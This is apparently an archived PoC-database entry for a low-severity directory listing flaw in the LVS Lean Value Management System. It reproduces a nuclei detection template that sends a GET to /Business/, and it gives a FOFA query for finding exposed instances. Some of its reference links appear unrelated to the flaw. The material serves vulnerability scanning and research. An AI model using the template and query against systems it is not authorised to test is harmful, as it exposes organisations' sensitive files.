---
title: 'lean-value-listing: LVS Lean Value Management System Business - Directory Listing'
cve: ''
severity: 低危
type: ''
vendor: ''
product: LVS Lean Value Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/lean-value-listing.yaml
biupoc_url: https://poc.biu.life/ti/_6d7yLPm2myUzfLVaqMNdzhJYU3W0Teg9z0WXFr6volsO9LtI06YHWYuQdc41HPYVG2FhirXaGwlzsSgHux0HLz_UONsFlwBx9YAl2js45mXcwEX6JlXWMlQ5RofXO6IBQ
references:
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://www.fujislelevator.com/about-us/
- https://www.scribd.com/document/750003702/nykaa
---

# lean-value-listing: LVS Lean Value Management System Business - Directory Listing

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_6d7yLPm2myUzfLVaqMNdzhJYU3W0Teg9z0WXFr6volsO9LtI06YHWYuQdc41HPYVG2FhirXaGwlzsSgHux0HLz_UONsFlwBx9YAl2js45mXcwEX6JlXWMlQ5RofXO6IBQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：LVS Lean Value Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Multiple systems of Hangzhou Jila Technology Co., Ltd. have been found to have directory traversal vulnerabilities. These vulnerabilities arise from the inadequate access controls implemented in the /Business/ directory. Malicious actors can potentially leverage these vulnerabilities to illicitly access sensitive information.

## PoC

```yaml
id: lean-value-listing

info:
  name: LVS Lean Value Management System Business - Directory Listing
  author: pussycat0x
  severity: low
  description: |
    Multiple systems of Hangzhou Jila Technology Co., Ltd. have been found to have directory traversal vulnerabilities. These vulnerabilities arise from the inadequate access controls implemented in the /Business/ directory. Malicious actors can potentially leverage these vulnerabilities to illicitly access sensitive information.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E5%90%89%E6%8B%89%E7%A7%91%E6%8A%80%20LVS%E7%B2%BE%E7%9B%8A%E4%BB%B7%E5%80%BC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20Business%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: "Supperd By 吉拉科技"
  tags: lean-value,misconfig,listing,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/Business/"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '/Business/'
          - 'AgencytaskList.aspx'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220698abc36e6f32ce54101302bf8ec0454b88e8c3233a4f2e2f5f5ea399f76021602203440ddb8d912be47bbff5e7f51b34f528d3e61675a7dbedfdbcc6ef77e6ddfb3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lean-value-listing-lvs-lean-value-management-system-business-directory-listing.yaml`](../../pocs/2025/2025_lean-value-listing-lvs-lean-value-management-system-business-directory-listing.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/lean-value-listing.yaml
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://www.fujislelevator.com/about-us/
- https://www.scribd.com/document/750003702/nykaa
